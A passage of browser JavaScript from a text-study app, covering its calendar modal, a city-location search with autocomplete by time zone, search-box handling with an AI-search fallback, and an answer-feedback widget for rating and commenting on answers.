            // still measures the card unscaled. Later opens only re-mark the days.
            // Without the motion module there is no entrance to keep clear of it.
            const firstBuild = !holidaysCalendar && Boolean(window.ShelahMotion?.present) && !globalThis.matchMedia?.('(prefers-reduced-motion: reduce)').matches;
            if (!firstBuild) {
                ensureCalendarLibrary();
                markCalendarDayKinds();
            }
            if (calendarSelectedKey) renderCalendarAgenda(); // re-localise if the language changed
            // Fades in like every other window (modalMotion). FullCalendar 7
            // follows the card's size itself (a ResizeObserver), so nothing
            // re-measures it afterwards.
            const origin = fromRoute ? null : calendarTrigger;
            calendarTrigger = null;
            const shown = presentEl(modal, { ...modalMotion(modal), replay: true, origin });
            if (firstBuild) {
                void Promise.resolve(shown).then(() => {
                    if (!modal.open) return; // closed before the entrance finished
                    if (card) card.style.transform = 'none';
                    ensureCalendarLibrary();
                    markCalendarDayKinds();
                });
            }
        };

        // Closing steps Back off the calendar's entry when the app pushed it
        // (router closeOverlay), else drops ?date= in place. Resolves once
        // the modal is gone and, after a Back, that entry is off screen --
        // so a text opened from the calendar is pushed from the page under it.
        // The Back's own popstate closes it again (hydrateRoute): that call
        // joins the close under way instead of restarting its fade.
        window.closeCalendarModal = function () {
            if (calendarClosing) return calendarClosing;
            const modal = /** @type {HTMLDialogElement | null} */ (document.getElementById('calendarModal'));
            window.ShelahCalendarDetail?.close({ immediate: true });
            const router = window.ShelahRouter;
            let steppedBack = null;
            if (router?.readRoute().date && router.closeOverlay('calendar', { date: null }) === 'back') {
                steppedBack = new Promise((resolve) => {
                    window.addEventListener('popstate', resolve, { once: true });
                    window.setTimeout(resolve, 500);
                });
            }
            const dismissed = dismissEl(modal, {
                ...modalMotion(modal),
                onHidden: () => { if (modal.open) modal.close(); },
            });
            const closing = (steppedBack === null ? Promise.resolve(dismissed) : Promise.all([dismissed, steppedBack]))
                .finally(() => { if (calendarClosing === closing) calendarClosing = null; });
            calendarClosing = closing;
            return closing;
        };

        // <dialog> closes on Escape natively; keep that path routed through
        // closeCalendarModal() (not the raw native close) so the 'hidden'
        // class toggle always runs -- this modal previously had no
        // Escape-to-close at all, so this keeps that same single code path
        // as the only way it closes, just adding Escape as a trigger for it.
        document.getElementById('calendarModal')?.addEventListener('cancel', function (e) {
            e.preventDefault();
            closeCalendarModal();
        });

        document.getElementById('calendarModal')?.addEventListener('click', function (e) {
            if (e.target === this) {
                closeCalendarModal();
            }
        });

        // Opens the calendar overlay directly on a ?date= deep link. Called
        // from hydrateRoute on load/back-forward, so it must not itself push
        // a new URL entry (selectCalendarDay's default pushUrl: false).
        function hydrateCalendarDate(dateKey) {
            if (!/^\d{4}-\d{2}-\d{2}$/.test(String(dateKey || ''))) return;
            window.openCalendarModal({ fromRoute: true });
            const [y, m, d] = dateKey.split('-').map(Number);
            gotoCalendarDate(new Date(y, m - 1, d));
            selectCalendarDay(dateKey, { scroll: true });
        }

        // Same date-jump as hydrateCalendarDate, but for a fresh user click
        // (the "Holiday Season" home widget's holiday name) rather than a
        // ?date= route already in the URL: openCalendarModal() here (not
        // {fromRoute: true}) pushes its own history entry, which
        // selectCalendarDay's pushUrl:true then corrects in place to this
        // date instead of leaving it on whatever was last selected.
        function openCalendarOnDate(dateKey) {
            if (!/^\d{4}-\d{2}-\d{2}$/.test(String(dateKey || ''))) return;
            window.openCalendarModal();
            const [y, m, d] = dateKey.split('-').map(Number);
            gotoCalendarDate(new Date(y, m - 1, d));
            selectCalendarDay(dateKey, { scroll: true, pushUrl: true });
        }

        function openTodayInCalendar() {
            openCalendarOnDate(calendarDateKey(new Date()));
        }

        // ─── City Location Search ─────────────────────────────────
        let citySearchOpen = false;

        window.openCitySearch = function () {
            const popover = document.getElementById('citySearchPopover');
            const btn = document.getElementById('citySearchBtn');
            if (!popover || !btn) return;

            citySearchOpen = !citySearchOpen;
            if (citySearchOpen) {
                // Position below the button
                const rect = btn.getBoundingClientRect();
                const sectionRect = btn.closest('.home-today-section').getBoundingClientRect();
                popover.style.top = (rect.bottom - sectionRect.top + 6) + 'px';
                presentEl(popover, { preset: 'popover', origin: btn });
                setTimeout(() => document.getElementById('citySearchInput')?.focus(), 50);
            } else {
                dismissEl(popover, { preset: 'popover' });
            }
        };

        function closeCitySearchPopover() {
            citySearchOpen = false;
            clearCitySuggestions();
            dismissEl(document.getElementById('citySearchPopover'), { preset: 'popover' });
        }

        // Sets the zmanim location the city box found, for this visit and the session.
        function applyCityLocation(location, shortName) {
            const statusEl = document.getElementById('citySearchStatus');
            if (!window.ShelahModules?.fetchZmanimAPI) {
                throw new Error('Zmanim module unavailable');
            }
            window.ShelahModules.cacheZmanimLocation(location);

            // Update server session
            fetch('/set_location', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(location)
            }).catch(() => { });

            // Fetch new zmanim
            window.ShelahModules.fetchZmanimAPI(location, buildZmanimDeps());
            window.ShelahModules.setCurrentZmanimLocationLabel(shortName);

            statusEl.classList.remove('hidden');
            statusEl.textContent = `${t('shell.using')} ${shortName}`;
            setTimeout(closeCitySearchPopover, 1200);
        }

        window.searchByCity = async function () {
            const input = /** @type {HTMLInputElement | null} */ (document.getElementById('citySearchInput'));
            const errorEl = document.getElementById('citySearchError');
            const statusEl = document.getElementById('citySearchStatus');
            const submitBtn = /** @type {HTMLButtonElement | null} */ (document.getElementById('citySearchSubmit'));
            if (!input) return;

            const city = input.value.trim();
            if (!city) return;

            errorEl.classList.add('hidden');
            statusEl.classList.remove('hidden');
            statusEl.textContent = t('shell.searching_2');
            submitBtn.disabled = true;

            try {
                const url = `/api/geocode?q=${encodeURIComponent(city)}&lang=${getCurrentLanguage()}`;
                const res = await fetch(url);
                const payload = await res.json();
                const results = payload?.results;

                if (!res.ok) {
                    errorEl.textContent = t('shell.search_failed_please_try_again_shortly');
                    errorEl.classList.remove('hidden');
                    statusEl.classList.add('hidden');
                    return;
                }

                if (!results || results.length === 0) {
                    errorEl.textContent = t('shell.city_not_found_try_a_different');
                    errorEl.classList.remove('hidden');
                    statusEl.classList.add('hidden');
                    return;
                }

                const { lat, lon, display_name } = results[0];
                const location = { lat: Number.parseFloat(lat), lon: Number.parseFloat(lon) };
                // Show short city name in location label
                const shortName = display_name.split(',').slice(0, 2).map((part) => part.trim()).join(', ');
                applyCityLocation(location, shortName);

            } catch {
                errorEl.textContent = t('shell.search_failed_check_your_connection');
                errorEl.classList.remove('hidden');
                statusEl.classList.add('hidden');
            } finally {
                submitBtn.disabled = false;
            }
        };

        // ── Places as the reader types ──────────────────────────────────────
        // /api/geocode/suggest answers each pause in typing with up to six places,
        // each with its time zone; a country with several zones ("United States")
        // comes back as one city per zone. The zone the reader's own clock is in
        // goes first. The top place's name is filled in after what was typed
        // (selected, so the next letter replaces it), and Enter takes the
        // highlighted place, or the top one.
        const CITY_SUGGEST_DELAY_MS = 150;
        const citySuggest = { items: [], active: -1, serial: 0, timer: 0, abort: null, queued: null, inflight: null };

        function readerTimeZone() {
            try {
                return Intl.DateTimeFormat().resolvedOptions().timeZone || '';
            } catch {
                return '';
            }
        }

        // "GMT-5" for a zone, or '' where the browser cannot say.
        function zoneOffsetLabel(timeZone) {
            if (!timeZone) return '';
            try {
                const parts = new Intl.DateTimeFormat('en-US', { timeZone, timeZoneName: 'shortOffset' }).formatToParts(new Date());
                return parts.find((part) => part.type === 'timeZoneName')?.value || '';
            } catch {
                return '';
            }
        }

        function foldPlaceName(text) {
            return String(text || '').normalize('NFD').replace(/[̀-ͯ]/g, '').toLowerCase();
        }

        // The reader's own zone first, marked, when the list is a country's zones:
        // the same zone name, or else the first zone whose clock reads the same now
        // (America/Toronto for a reader on America/New_York).
        function orderCitySuggestions(items) {
            const own = readerTimeZone();
            const zones = items.filter((item) => item.kind === 'zone' && own);
            let mine = zones.filter((item) => item.timezone === own);
            if (!mine.length) {
                const ownOffset = zoneOffsetLabel(own);
                mine = zones.filter((item) => ownOffset && zoneOffsetLabel(item.timezone) === ownOffset).slice(0, 1);
            }
            if (!mine.length) return items;
            return [...mine.map((item) => ({ ...item, yours: true })), ...items.filter((item) => !mine.includes(item))];
        }

        function cityOptionId(index) {
            return `cityOption-${index}`;
        }

        function cityShortName(item) {
            const region = String(item.detail || '').split(',')[0].trim();
            return region ? `${item.name}, ${region}` : item.name;
        }

        function renderCitySuggestions() {
            const list = document.getElementById('citySuggestList');
            const input = /** @type {HTMLInputElement | null} */ (document.getElementById('citySearchInput'));
            const statusEl = document.getElementById('citySuggestStatus');
            if (!list || !input) return;
            const { items, active } = citySuggest;
            list.setAttribute('aria-label', t('shell.matching_places'));
            list.innerHTML = items.map((item, index) => {
                const offset = zoneOffsetLabel(item.timezone);
                const detail = [item.detail, offset].filter(Boolean).map(escapeHtml).join(' · ');
                const yours = item.yours
                    ? `<span class="city-suggest-badge">${escapeHtml(t('shell.your_time_zone'))}</span>`
                    : '';
                return `<li role="option" id="${cityOptionId(index)}" data-index="${index}" class="city-suggest-item"
                    aria-selected="${index === active ? 'true' : 'false'}">
                    <span class="city-suggest-name">${escapeHtml(item.name)}${yours}</span>
                    <span class="city-suggest-detail">${detail}</span>
                </li>`;
            }).join('');
            const open = items.length > 0;
            list.classList.toggle('hidden', !open);
            input.setAttribute('aria-expanded', open ? 'true' : 'false');
            if (active >= 0 && open) {
                input.setAttribute('aria-activedescendant', cityOptionId(active));
                document.getElementById(cityOptionId(active))?.scrollIntoView?.({ block: 'nearest' });
            } else {
                input.removeAttribute('aria-activedescendant');
            }
            if (statusEl) {
                statusEl.textContent = open
                    ? t('shell.places', { count: items.length })
                    : '';
            }
        }

        function clearCitySuggestions() {
            citySuggest.serial += 1;
            citySuggest.abort?.abort();
            citySuggest.abort = null;
            clearTimeout(citySuggest.timer);
            citySuggest.queued = null;
            citySuggest.inflight = null;
            citySuggest.items = [];
            citySuggest.active = -1;
            renderCitySuggestions();
        }

        // Fills in the rest of the top place's name after what was typed, selected.
        function completeCityInput(input, typed) {
            const top = citySuggest.items[0];
            if (!top || input.value !== typed || document.activeElement !== input) return;
            const name = String(top.name || '');
            if (!typed || name.length <= typed.length || !foldPlaceName(name).startsWith(foldPlaceName(typed))) return;
            input.value = typed + name.slice(typed.length);
            input.setSelectionRange(typed.length, input.value.length);
        }

        async function fetchCitySuggestions(typed, complete) {
            const serial = ++citySuggest.serial;
            citySuggest.abort?.abort();
            const controller = typeof AbortController === 'function' ? new AbortController() : null;
            citySuggest.abort = controller;
            try {
                const url = `/api/geocode/suggest?q=${encodeURIComponent(typed.trim())}&lang=${getCurrentLanguage()}`;
                const res = await fetch(url, controller ? { signal: controller.signal } : undefined);
                const payload = res.ok ? await res.json() : null;
                if (serial !== citySuggest.serial) return;
                const results = Array.isArray(payload?.results) ? payload.results : [];
                citySuggest.items = orderCitySuggestions(results);
                citySuggest.active = citySuggest.items.length ? 0 : -1;
                renderCitySuggestions();
                const input = /** @type {HTMLInputElement | null} */ (document.getElementById('citySearchInput'));
                if (complete && input) completeCityInput(input, typed);
            } catch {
                if (serial === citySuggest.serial) clearCitySuggestions();
            }
        }

        function onCityInput(event) {
            const input = event.target;
            const typed = input.value;
            document.getElementById('citySearchError')?.classList.add('hidden');
            document.getElementById('citySearchStatus')?.classList.add('hidden');
            clearTimeout(citySuggest.timer);
            if (typed.trim().length < 2) {
                clearCitySuggestions();
                return;
            }
            // Only a letter typed at the end is completed: never while deleting or editing mid-word.
            const complete = String(event.inputType || 'insertText').startsWith('insert')
                && input.selectionStart === typed.length;
            citySuggest.queued = typed;
            citySuggest.timer = setTimeout(() => {
                citySuggest.queued = null;
                citySuggest.inflight = fetchCitySuggestions(typed, complete);
            }, CITY_SUGGEST_DELAY_MS);
        }

        // Enter right after a letter: wait for that letter's places, so the
        // choice is never a place listed for an earlier, shorter text.
        async function settleCitySuggestions() {
            if (citySuggest.queued !== null) {
                clearTimeout(citySuggest.timer);
                const typed = citySuggest.queued;
                citySuggest.queued = null;
                citySuggest.inflight = fetchCitySuggestions(typed, false);
            }
            await citySuggest.inflight;
        }

        async function acceptCityInput() {
            try {
                await settleCitySuggestions();
            } catch {
                // No suggestions to choose from; the plain search below still runs.
            }
            if (!chooseCitySuggestion(Math.max(citySuggest.active, 0))) searchByCity();
        }
        window.acceptCityInput = acceptCityInput;

        function chooseCitySuggestion(index) {
            const item = citySuggest.items[index];
            const input = /** @type {HTMLInputElement | null} */ (document.getElementById('citySearchInput'));
            if (!item) return false;
            if (input) input.value = item.name;
            document.getElementById('citySearchError')?.classList.add('hidden');
            clearCitySuggestions();
            try {
                applyCityLocation({ lat: Number(item.lat), lon: Number(item.lon) }, cityShortName(item));
            } catch {
                const errorEl = document.getElementById('citySearchError');
                errorEl.textContent = t('shell.search_failed_check_your_connection');
                errorEl.classList.remove('hidden');
            }
            return true;
        }
        window.chooseCitySuggestion = chooseCitySuggestion;

        function moveCitySuggestion(step) {
            const count = citySuggest.items.length;
            if (!count) return;
            citySuggest.active = (citySuggest.active + step + count) % count;
            renderCitySuggestions();
        }

        document.addEventListener('input', function (e) {
            if (/** @type {Element | null} */ (e.target)?.id === 'citySearchInput') onCityInput(e);
        });

        const citySuggestList = document.getElementById('citySuggestList');
        // mousedown keeps the focus in the box, so the click lands on the place.
        citySuggestList?.addEventListener('mousedown', (e) => e.preventDefault());
        citySuggestList?.addEventListener('click', function (e) {
            const option = /** @type {Element} */ (e.target).closest?.('[role="option"]');
            if (option) chooseCitySuggestion(Number(option.dataset.index));
        });

        // Enter takes the highlighted place (else asks the geocoder); arrows move.
        document.addEventListener('keydown', function (e) {
            const inCityBox = document.activeElement?.id === 'citySearchInput';
            if (inCityBox && (e.key === 'ArrowDown' || e.key === 'ArrowUp') && citySuggest.items.length) {
                e.preventDefault();
                moveCitySuggestion(e.key === 'ArrowDown' ? 1 : -1);
                return;
            }
            if (e.key === 'Enter' && inCityBox) {
                e.preventDefault();
                void acceptCityInput();
                return;
            }
            if (e.key === 'Escape' && citySuggest.items.length && inCityBox) {
                clearCitySuggestions();
                return;
            }
            if (e.key === 'Escape' && citySearchOpen) {
                closeCitySearchPopover();
            }
        });

        // Close city search on outside click
        document.addEventListener('click', function (e) {
            if (!citySearchOpen) return;
            const popover = document.getElementById('citySearchPopover');
            const btn = document.getElementById('citySearchBtn');
            if (popover && btn && !popover.contains(/** @type {Node} */ (e.target)) && !btn.contains(/** @type {Node} */ (e.target))) {
                closeCitySearchPopover();
            }
        });
        // ─────────────────────────────────────────────────────────

        const debouncedSuggestionFetch = debounce(fetchOmniboxSuggestions, 250);

        searchInput.addEventListener('input', () => {
            suppressSuggestionMenu = false;
            debouncedSuggestionFetch(searchInput.value);
        });

        searchInput.addEventListener('focus', () => {
            if (suppressSuggestionMenu) return;
            if (isMobileViewport()) {
                setMobileSearchExpanded(true);
            }
            if ((searchInput.value || '').trim().length >= 2) {
                void fetchOmniboxSuggestions(searchInput.value);
            }
        });

        searchInput.addEventListener('keydown', async (e) => {
            if (searchSuggestions.classList.contains('hidden')) return;

            if (e.key === 'ArrowDown') {
                e.preventDefault();
                appState.activeSuggestionIndex = Math.min(
                    appState.activeSuggestionIndex + 1,
                    appState.suggestionItems.length - 1
                );
                renderSearchSuggestions();
                return;
            }

            if (e.key === 'ArrowUp') {
                e.preventDefault();
                appState.activeSuggestionIndex = Math.max(appState.activeSuggestionIndex - 1, -1);
                renderSearchSuggestions();
                return;
            }

            if (e.key === 'Escape') {
                cancelSuggestionFetch();
                hideSearchSuggestions();
                return;
            }

            if (e.key === 'Enter' && appState.activeSuggestionIndex >= 0) {
                e.preventDefault();
                const selected = appState.suggestionItems[appState.activeSuggestionIndex];
                const query = searchInput.value.trim();
                if (isMobileViewport()) setMobileSearchExpanded(false);
                await openSearchTarget(selected, query);
            }
        });

        document.addEventListener('keydown', (e) => {
            if (e.key !== 'Escape') return;
            if (!appState.prefs.shulMode) return;

            appState.prefs.shulMode = false;
            if (shulModeToggle) {
                shulModeToggle.checked = false;
            }
            savePrefs();
            applyShulMode();
        });

        // Pressing an option must not take focus from the field: the list
        // stays a popup of the input (and the phone keyboard stays up).
        searchSuggestions.addEventListener('mousedown', (e) => {
            if (/** @type {Element} */ (e.target).closest('.suggestion-item')) e.preventDefault();
        });

        searchSuggestions.addEventListener('click', async (e) => {
            const btn = /** @type {Element} */ (e.target).closest('.suggestion-item');
            if (!btn) return;
            const index = Number(btn.dataset.index);
            const selected = appState.suggestionItems[index];
            const query = searchInput.value.trim();
            // Picking a topic is the end of searching: put the normal top bar back
            // right away instead of after the (network-bound) navigation finishes.
            setMobileSearchExpanded(false);
            await openSearchTarget(selected, query);
        });

        // Tapping anywhere outside the open search field (and outside the tab bar,
        // whose buttons manage the search state themselves) closes it again.
        document.addEventListener('click', (e) => {
            if (!document.body.classList.contains('mobile-search-open')) return;
            if (/** @type {Element} */ (e.target).closest?.('.topbar-search-wrap, .mobile-search-tray, #convHistoryPop') || mobileBottomTabs?.contains(/** @type {Node} */ (e.target))) return;
            hideSearchSuggestions();
            setMobileSearchExpanded(false);
        });

        document.addEventListener('keydown', (e) => {
            if (e.key !== 'Escape' || !document.body.classList.contains('mobile-search-open')) return;
            hideSearchSuggestions();
            setMobileSearchExpanded(false);
        });

        document.addEventListener('click', (e) => {
            if (!searchForm.contains(/** @type {Node} */ (e.target))) {
                hideSearchSuggestions();
            }
            if (settingsMenuContainer && !settingsMenuContainer.contains(/** @type {Node} */ (e.target))) {
                closeSettingsMenu();
            }
            if (userProfileMenuContainer && !userProfileMenuContainer.contains(/** @type {Node} */ (e.target))) {
                closeUserProfileMenu();
            }
            if (readerSettingsPanel
                && !readerSettingsPanel.contains(/** @type {Node} */ (e.target))
                && !readerSettingsBtn?.contains(/** @type {Node} */ (e.target))) {
                closeReaderSettingsPanel();
            }
        });

        // SUBMIT SEARCH LOGIC - Inline text navigation first, AI fallback second
        searchForm.addEventListener('submit', async (e) => {
            e.preventDefault();
            const question = sanitizeQuestionInput(searchInput.value);
            if (!question) return;

            if (question !== searchInput.value.trim()) {
                searchInput.value = question;
            }

            // The phone's search closes with the navigation it leads to, or stays
            // open to show a question loading (handleAiSearch closes it at the end).
            searchInput.blur();

            if (appState.activeSuggestionIndex >= 0 && appState.suggestionItems[appState.activeSuggestionIndex]) {
                await openSearchTarget(appState.suggestionItems[appState.activeSuggestionIndex], question);
                return;
            }

            // Use search as in-page navigation for topical/book lookups (e.g., "Genesis").
            if (!shouldPreferAiSearch(question)) {
                try {
                    const target = await resolveSearchTarget(question);
                    if (target && await openSearchTarget(target, question)) {
                        return;
                    }
                } catch {
                    // Fall back to AI search below when text resolution fails.
                }
            }

            await handleAiSearch(question);
            hideSearchSuggestions();
        });

        // Answer feedback widget. `container` is the target
        // div, `data` is the /ask response (data.meta carries mode/language/
        // fallback/safety_class — the same fields on every response branch,
        // see app.py::ask_question), `queryTitle` is the raw question text
        // (hashed server-side in backend/routes_feedback.py, never stored
        // verbatim).
        // Trusted, static icon markup only -- same pattern as
        // _PRIVACY_STATUS_ICONS below (built once at load from the server-rendered path data into
        // raw <path> markup, never combined with dynamic data via innerHTML).
        const _ANSWER_FEEDBACK_ICONS = {
            up: phosphorPathMarkup('thumbs-up'),
            down: phosphorPathMarkup('thumbs-down'),
            comment: phosphorPathMarkup('chat-text'),
        };

        // Which stored answer a rating is about: the owner's ask_history id,
        // or on a public shared link (/a/<token>) the token -- the server
        // resolves it to the row and never stores it (backend/routes_feedback.py
        // _linked_answer). An answer that was never stored sends neither.
        function feedbackAnswerLink(data) {
            if (data?.public) return data.share_token ? { share_token: String(data.share_token) } : {};
            const id = String(data?.history_id || data?.id || '').trim();
            return window.ShelahAskHistory?.isHistoryId(id) ? { history_id: id } : {};
        }

        // How long "Add a comment" stays beside the thanks after a rating.
        const FEEDBACK_COMMENT_WINDOW_MS = 10000;

        // The quiet "Add a comment" control. It only appears once the reader has
        // rated, beside the green thanks, for FEEDBACK_COMMENT_WINDOW_MS.
        function feedbackCommentButtonHtml() {
            return `<button type="button" class="answer-feedback-comment-btn" aria-expanded="false">
                <svg viewBox="0 0 256 256" fill="currentColor" aria-hidden="true">${_ANSWER_FEEDBACK_ICONS.comment}</svg>
                <span>${t('shell.add_a_comment')}</span></button>`;
        }

        // The two thumbs. `choice` is the pressed one ('' for none); they are
        // disabled once rated, and live again while the reader edits.
        function feedbackThumbsHtml(choice = '', disabled = false) {
            const thumb = (verdict, label, icon) => `<button type="button" class="answer-feedback-btn" data-verdict="${verdict}"
                aria-pressed="${choice === verdict}"${disabled ? ' disabled' : ''}
                aria-label="${label}"><svg viewBox="0 0 256 256" fill="currentColor" aria-hidden="true">${icon}</svg></button>`;
            return `<span class="answer-feedback-prompt">${t('shell.was_this_answer_helpful')}</span>
                ${thumb('helpful', t('shell.helpful'), _ANSWER_FEEDBACK_ICONS.up)}
                ${thumb('not_helpful', t('shell.not_helpful'), _ANSWER_FEEDBACK_ICONS.down)}`;
        }

        // A reader can change what they sent: the server answers a rating with
        // its row id, and "Edit feedback" PATCHes that row (only the account or
        // device that wrote it may, backend/routes_feedback.py). Without an id
        // (an older server, a failed save) the widget works as it always did.
        function renderFeedbackWidget(container, data, queryTitle) {
            if (!container) return;
            const answerLink = feedbackAnswerLink(data);
            container.innerHTML = `
                <div class="answer-feedback" data-feedback-state="idle">
                    ${feedbackThumbsHtml()}
                </div>
            `;
            const root = container.querySelector('.answer-feedback');
            let rated = ''; // 'helpful' | 'not_helpful' once a thumb was pressed
            let savedComment = '';
            let rowId = null; // the stored row, once the server has said which
            let ratingSaved = Promise.resolve({ ok: false, id: null });
            let commentTimer = null;

            // { ok, id }: ok when the server took it. A rating is best-effort (a
            // reader is never told it was lost); a typed comment is not, so it
            // reports back.
            async function submitFeedback(verdict, comment) {
                try {
                    const headers = await authHeaders({ 'Content-Type': 'application/json' });
                    const response = await fetch('/api/feedback', {
                        method: 'POST',
                        headers,
                        body: JSON.stringify({
                            question: queryTitle || '',
                            verdict,
                            comment: comment || '',
                            mode: data?.meta?.mode || 'balanced',
                            language: data?.meta?.language || 'en',
                            fallback: !!data?.meta?.fallback,
                            safety_class: data?.meta?.safety_class || 'ok',
                            ...answerLink,
                        }),
                    });
                    if (response?.ok === false) return { ok: false, id: null };
                    const body = await response.json().catch(() => null);
                    const id = String(body?.id || '');
                    return { ok: true, id: /^[0-9a-f-]{36}$/i.test(id) ? id : null };
                } catch {
                    return { ok: false, id: null };
                }
            }

            async function editFeedback(verdict, comment) {
                try {
                    const headers = await authHeaders({ 'Content-Type': 'application/json' });
                    const response = await fetch(`/api/feedback/${rowId}`, {
                        method: 'PATCH',
                        headers,
                        body: JSON.stringify({ verdict, comment, question: queryTitle || '' }),
                    });
                    return response?.ok !== false;
                } catch {
                    return false;
                }
            }

            function commentButton() {
                return root.querySelector('.answer-feedback-comment-btn');
            }

            function editButtonHtml() {
                return `<button type="button" class="answer-feedback-comment-btn answer-feedback-edit">${t('shell.edit_feedback')}</button>`;
            }

            function closeCommentRow({ refocus = false } = {}) {
                root.querySelector('.answer-feedback-comment-row')?.remove();
                const toggle = commentButton();
                if (toggle) {
                    toggle.setAttribute('aria-expanded', 'false');
                    if (refocus) toggle.focus();
                }
                if (root.dataset.feedbackState === 'commenting' && !rated) root.dataset.feedbackState = 'idle';
                if (rated && root.dataset.feedbackState === 'done') startCommentWindow();
            }

            // The settled state: thanks, then "Edit feedback" once the row id is
            // known (or, without one, the comment control after a thumbs-up).
            // Focus that was inside the widget moves to the control left, so it
            // never drops to the page.
            // Right after a rating (`withComment`) the thanks come with "Add a
            // comment" for FEEDBACK_COMMENT_WINDOW_MS; after that, or after a
            // comment was sent or declined, only "Edit feedback" stays (once the
            // row id is known).
            function showThanks(withComment, message = t('shell.thank_you_for_your_feedback')) {
                const hadFocus = root.contains(document.activeElement);
                stopCommentWindow();
                root.dataset.feedbackState = 'done';
                let control = '';
                if (withComment) control = feedbackCommentButtonHtml();
                else if (rowId) control = editButtonHtml();
                root.innerHTML = `<span class="answer-feedback-thanks" role="status">${message}</span>${control}`;
                bindCommentButton();
                bindEditButton();
                if (withComment) startCommentWindow();
                if (hadFocus) (root.querySelector('button') || root).focus?.();
            }

            // :focus-visible / :hover can throw in engines that lack them (jsdom).
            function safeMatches(el, selector) {
                try { return el.matches(selector); } catch { return false; }
            }

            function stopCommentWindow() {
                if (commentTimer !== null) clearTimeout(commentTimer);
                commentTimer = null;
            }

            function startCommentWindow(ms = FEEDBACK_COMMENT_WINDOW_MS) {
                stopCommentWindow();
                commentTimer = setTimeout(endCommentWindow, ms);
            }

            // The window closed: "Add a comment" fades out (Edit takes its place
            // once the row id is known). Not while the reader is on it or writing:
            // it waits until they leave it, then gives them a moment more.
            function endCommentWindow() {
                commentTimer = null;
                const toggle = commentButton();
                if (!toggle || toggle.classList.contains('answer-feedback-edit')) return;
                if (root.querySelector('.answer-feedback-comment-row')) return;
                // A keyboard reader on it, or a pointer resting on it: wait.
                if (safeMatches(toggle, ':focus-visible') || safeMatches(toggle, ':hover')) {
                    const later = () => {
                        toggle.removeEventListener('blur', later);
                        toggle.removeEventListener('mouseleave', later);
                        startCommentWindow(2000);
                    };
                    toggle.addEventListener('blur', later);
                    toggle.addEventListener('mouseleave', later);
                    return;
                }
                void ratingSaved.then(() => {
                    if (!toggle.isConnected || root.querySelector('.answer-feedback-comment-row')) return;
                    const swap = () => {
                        if (!toggle.isConnected) return;
                        const hadFocus = toggle === document.activeElement;
                        toggle.remove();
                        if (rowId && !root.querySelector('.answer-feedback-edit')) {
                            root.insertAdjacentHTML('beforeend', editButtonHtml());
                            bindEditButton();
                        }
                        // Never drop focus to the page: Edit, or else the thanks.
                        if (hadFocus) {
                            const thanks = root.querySelector('.answer-feedback-thanks');
                            thanks?.setAttribute('tabindex', '-1');
                            (root.querySelector('.answer-feedback-edit') || thanks)?.focus({ preventScroll: true });
                        }
                    };
                    const still = window.matchMedia?.('(prefers-reduced-motion: reduce)').matches;
                    if (still || typeof toggle.animate !== 'function') { swap(); return; }
                    toggle.animate([{ opacity: 1 }, { opacity: 0, transform: 'scale(0.97)' }],
                        { duration: 150, easing: 'cubic-bezier(0.23, 1, 0.32, 1)', fill: 'forwards' })
                        .finished.then(swap, swap);
                });
            }

            // The comment is a row of its own when the reader has not rated, and
            // after a thumbs-up. After a rating with a known row it edits that
            // row; without one it travels with the verdict as a second row (the
            // original contract, so it still saves before the edit migration).
            async function saveComment(text) {
                if (rated) {
                    await ratingSaved;
                    if (rowId) return editFeedback(rated, text);
                    return (await submitFeedback(rated === 'not_helpful' ? 'not_helpful' : 'comment', text)).ok;
                }
                const result = await submitFeedback('comment', text);
                if (result.ok && result.id) rowId = result.id;
                return result.ok;
            }

            async function sendComment(row) {
                const field = row.querySelector('textarea');
                const text = field.value.trim();
                if (!text) {
                    if (rated) showThanks(false);
                    else field.focus();
                    return;
                }
                const send = row.querySelector('.answer-feedback-submit');
                const problem = row.querySelector('.answer-feedback-error');
                send.disabled = true;
                problem.hidden = true;
                if (await saveComment(text)) {
                    savedComment = text;
                    showThanks(false);
                    return;
                }
                send.disabled = false;
                problem.hidden = false;
                field.focus();
            }

            function commentRowHtml({ edit = false, skip = false } = {}) {
                return `
                    <textarea maxlength="500" dir="auto"></textarea>
                    <p class="answer-feedback-error" role="alert" hidden>${t('shell.could_not_send_that_please_try')}</p>
                    <div class="answer-feedback-actions">
                        <button type="button" class="answer-feedback-submit"></button>
                        ${edit ? `<button type="button" class="answer-feedback-secondary answer-feedback-cancel">${t('shell.cancel')}</button>` : ''}
                        ${skip ? `<button type="button" class="answer-feedback-secondary answer-feedback-skip">${t('shell.no_thanks')}</button>` : ''}
                    </div>
                `;
            }

            function openCommentRow() {
                let row = root.querySelector('.answer-feedback-comment-row');
                if (!row) {
                    row = document.createElement('div');
                    row.className = 'answer-feedback-comment-row';
                    row.innerHTML = commentRowHtml({ skip: rated === 'not_helpful' });
                    root.appendChild(row);
                    row.querySelector('.answer-feedback-submit').addEventListener('click', () => { void sendComment(row); });
                    row.querySelector('.answer-feedback-skip')?.addEventListener('click', () => showThanks(false));
                    row.querySelector('textarea').addEventListener('keydown', (event) => {
                        if (event.key === 'Escape') {
                            event.preventDefault();
                            // Rated: the prompt is optional, so Escape is "No thanks".
                            if (rated) showThanks(false);
                            else closeCommentRow({ refocus: true });
                        } else if (event.key === 'Enter' && (event.metaKey || event.ctrlKey)) {
                            event.preventDefault();
                            void sendComment(row);
                        }
                    });
                } else if (rated === 'not_helpful' && !row.querySelector('.answer-feedback-skip')) {
                    // Thumbs-down while a comment was already open: it is now optional.
                    row.querySelector('.answer-feedback-actions').insertAdjacentHTML('beforeend',
                        `<button type="button" class="answer-feedback-secondary answer-feedback-skip">${t('shell.no_thanks')}</button>`);
                    row.querySelector('.answer-feedback-skip').addEventListener('click', () => showThanks(false));
                }
                const field = row.querySelector('textarea');
                const prompt = rated === 'not_helpful'
                    ? t('shell.what_went_wrong_optional')
                    : t('shell.add_a_comment');
                field.placeholder = prompt;
                field.setAttribute('aria-label', prompt);
                row.querySelector('.answer-feedback-submit').textContent = rated === 'not_helpful'
                    ? t('shell.send_feedback')
                    : t('shell.send_comment');
                const toggle = commentButton();
                if (toggle) toggle.setAttribute('aria-expanded', 'true');
                return field;
            }

            // Edit: the thumbs come back live with the saved one pressed, and the
            // comment box holds what was sent. Save changes that row; Cancel (or
            // Escape) leaves it exactly as it was.
            function openEditor() {
                let choice = rated;
                root.dataset.feedbackState = 'editing';
                root.innerHTML = `${feedbackThumbsHtml(choice)}<div class="answer-feedback-comment-row">${commentRowHtml({ edit: true })}</div>`;
                const thumbs = Array.from(root.querySelectorAll('.answer-feedback-btn'));
                const row = root.querySelector('.answer-feedback-comment-row');
                const field = row.querySelector('textarea');
